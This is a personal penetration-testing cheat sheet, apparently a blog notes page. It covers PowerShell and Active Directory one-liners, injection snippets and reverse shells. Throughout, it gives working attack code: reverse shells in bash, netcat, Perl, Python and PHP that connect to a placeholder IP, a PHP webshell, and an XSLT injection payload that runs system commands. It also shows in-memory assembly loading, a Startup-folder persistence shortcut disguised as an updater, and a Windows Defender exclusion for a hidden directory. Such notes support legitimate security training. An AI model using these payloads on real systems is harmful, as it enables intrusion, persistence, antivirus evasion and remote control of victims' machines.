---
layout: single
title: Notes
permalink: /notes/
author_profile: true
toc: true
toc_sticky: true
description: "Powershell/AD, snippets, shells and useful websites"
---

## Powershell/AD
### One liner run command as another user

```powershell
$secpasswd = ConvertTo-SecureString "xxxxx" -AsPlainText -Force; $creds = New-Object System.Management.Automation.PSCredential("DOMAIN\USER", $secpasswd); Invoke-Command -ComputerName re -Credential $creds -ScriptBlock {c:\path\to\cmd.exe 10.10.10.1 9003 -e cmd}
```

### One liner to execute base64 encoded assembly

```powershell
[System.Reflection.Assembly]::Load([System.Convert]::FromBase64String(<base64-str-here>)).EntryPoint.Invoke($null,@(,([string[]](""))))
```
  
### Run arbitrary assembly

```powershell
$as.EntryPoint.Invoke($null, @(,[string[]]("arg1", "arg2", "etc")))
```

### Download file

```powershell
iwr -Uri <url> -OutFile <name>
```

### Powershell-friendly base64 from Linux

```bash
echo -n '<text>' | iconv -f UTF8 -t UTF16LE | base64 -w0
```

### Base64 encode file

```powershell
[Convert]::ToBase64String([IO.File]::ReadAllBytes(<file-path>))
```

### Create a shortcut lnk one-liner

```powershell
$Shortcut = (New-Object -comObject WScript.Shell).CreateShortcut("C:\users\<user>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\updater.lnk"); $Shortcut.TargetPath = "C:\users\<user>\AppData\updater2.exe";$Shortcut.Save()
```

### Create a Windows Defender exclusion

```powershell
Add-MpPreference -ExclusionPath "C:\users\lolcats\AppData\mysketchdir"
```

### SSH as domain user

```bash
ssh -l <user>@<domain> <hostname>
```

### Various AD commands without AD cmdlets

Get machines

```powershell
([adsi]"WinNT://$((Get-WMIObject Win32_ComputerSystem).Domain)").Children | Where-Object {$_.schemaclassname -eq 'computer'}
```

Domain user properties

```powershell
([adsisearcher]"(samaccountname=$env:USERNAME)").FindOne().Properties
```

```
givenname
codepage
objectcategory
dscorepropagationdata
usnchanged
instancetype
logoncount
name
badpasswordtime
pwdlastset
objectclass
badpwdcount
samaccounttype
lastlogontimestamp
usncreated
sn
objectguid
memberof
whencreated
adspath
useraccountcontrol
cn
countrycode
primarygroupid
whenchanged
lastlogon
distinguishedname
samaccountname
objectsid
lastlogoff
displayname
accountexpires
userprincipalname
```

Get all groups and members of

```powershell
([adsisearcher]'(&(objectCategory=group))').FindAll().Properties | % {$m=([ADSI]"LDAP://$($_.distinguishedname)").Member;if($m){write-host "Group: "$_.name;$m}} | % { ([adsisearcher]"(distinguishedname=$_)").FindOne().Properties.samaccountname }
```

## Snippets

### XSLT Read Output
Snippet for use in XSLT injection to read a single line of output from the command. This example uses the `id` command
```
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime" xmlns:process="http://xml.apache.org/xalan/java/java.lang.Process" xmlns:instrrdr="http://xml.apache.org/xalan/java/java.io.InputStreamReader" xmlns:buf="http://xml.apache.org/xalan/java/java.io.BufferedReader" xmlns:obj="http://xml.apache.org/xalan/java/java.lang.Object">
<xsl:template match="/">
<xsl:variable name="cmd">id</xsl:variable>
<xsl:variable name="rtobject" select="rt:getRuntime()"/>
<xsl:variable name="process" select="rt:exec($rtobject,$cmd)"/>
<xsl:variable name="inputStream" select="process:getInputStream($process)"/>
<xsl:variable name="inputStreamRdr" select="instrrdr:new($inputStream)"/>
<xsl:variable name="bufReader" select="buf:new($inputStreamRdr)"/>
<xsl:variable name="ts" select="obj:toString(buf:readLine($bufReader))"/>
<xsl:value-of select="$ts" />
</xsl:template>
</xsl:stylesheet>
```
### Burp Proxy Oneliner

```
proxies = dict.fromkeys(['http','https'],'http://127.0.0.1:8080')

requests.get(<url>, proxies=proxies)
```
### Python Multipart Form Request
```
upload_data = {
        'parameter': (None, <parameter-value>),
        'file': (<file-name>, <file-content>), <content-type>
    }
upload_req = requests.post(<url>, files=upload_data)
```
## Shells
### Upgrade to PTY
Python

```bash
python -c 'import pty;pty.spawn("/bin/bash");'
```

Python 3

```bash
python3 -c 'import pty;pty.spawn("/bin/bash");'
```


### Bash
Regular

```bash
bash -i >& /dev/tcp/10.0.0.1/8888 0>&1
```

Background process

```bash
bash -c '(bash -i >& /dev/tcp/10.0.0.1/8888 0>&1)&'
```

### nc no e

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 127.0.0.1 4444
```

### Perl

```bash
perl -e 'use Socket;$i="10.0.0.1";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

### Python
One Liner

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

In a script  

```
import socket
import subprocess
import os

s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.0.0.1",1234))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
p = subprocess.call(["/bin/sh","-i"])
```
### PHP
Webshell

```php
<?php echo system($_GET['cmd']); ?>
```

Bash reverse shell

```php
<?php system(bash -c '(bash -i >& /dev/tcp/10.0.0.1/8888 0>&1)&'); ?>
```

### Sites/Cheat sheets
#### PayloadsAllTheThings
[Reverse shell cheat sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
#### Pentestmonkey
[Reverse shell cheat sheet](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)

## Resources(Useful Websites)
### General/OSCP

- [https://guif.re](https://guif.re)
- [https://scund00r.com/all/oscp/2018/02/25/passing-oscp.html](https://scund00r.com/all/oscp/2018/02/25/passing-oscp.html)

### Privilege Escalation
#### Linux

- [https://guif.re/linuxeop](https://guif.re/linuxeop)
- [https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)

#### Windows

- [https://guif.re/windowseop](https://guif.re/windowseop)
- [https://www.fuzzysecurity.com/tutorials/16.html](https://www.fuzzysecurity.com/tutorials/16.html)
- [Railgun](https://docs.metasploit.com/docs/development/developing-modules/libraries/how-to-use-railgun-for-windows-post-exploitation.html)

### Active Directory
#### Offense

- [https://blog.harmj0y.net/](https://blog.harmj0y.net/)
- [https://adsecurity.org/](https://adsecurity.org/)
- [https://medium.com/@adam.toscher/top-five-ways-i-got-domain-admin-on-your-internal-network-before-lunch-2018-edition-82259ab73aaa](https://medium.com/@adam.toscher/top-five-ways-i-got-domain-admin-on-your-internal-network-before-lunch-2018-edition-82259ab73aaa)

#### Defense

- [https://medium.com/blue-team/preventing-mimikatz-attacks-ed283e7ebdd5](https://medium.com/blue-team/preventing-mimikatz-attacks-ed283e7ebdd5)

### Web App

- [https://guif.re/webtesting](https://guif.re/webtesting)
- [https://www.apriorit.com/dev-blog/622-qa-web-application-pen-testing-owasp-checklist](https://www.apriorit.com/dev-blog/622-qa-web-application-pen-testing-owasp-checklist)
- [https://github.com/blabla1337/skf-labs](https://github.com/blabla1337/skf-labs)

### Buffer Overflow

- [https://github.com/stephenbradshaw/vulnserver](https://github.com/stephenbradshaw/vulnserver)
- [https://www.youtube.com/watch?v=qSnPayW6F7U&list=PLLKT__MCUeix3O0DPbmuaRuR_4Hxo4m3G](https://www.youtube.com/watch?v=qSnPayW6F7U&list=PLLKT__MCUeix3O0DPbmuaRuR_4Hxo4m3G)
- [http://netsec.ws/?p=180](http://netsec.ws/?p=180)
- [https://dl.packetstormsecurity.net/papers/general/overflows_and_more.pdf](https://dl.packetstormsecurity.net/papers/general/overflows_and_more.pdf)

### Wireless

- [https://www.aircrack-ng.org/doku.php?id=cracking_wpa](https://www.aircrack-ng.org/doku.php?id=cracking_wpa)

### Tools

- [https://github.com/worawit/MS17-010](https://github.com/worawit/MS17-010)
- [https://github.com/danielmiessler/SecLists](https://github.com/danielmiessler/SecLists)
- [https://www.exploit-db.com/](https://www.exploit-db.com/)
- [https://github.com/zricethezav/gitleaks](https://github.com/zricethezav/gitleaks)
- [https://crt.sh/](https://crt.sh/)


<script src="/assets/js/copy-code.js"></script>
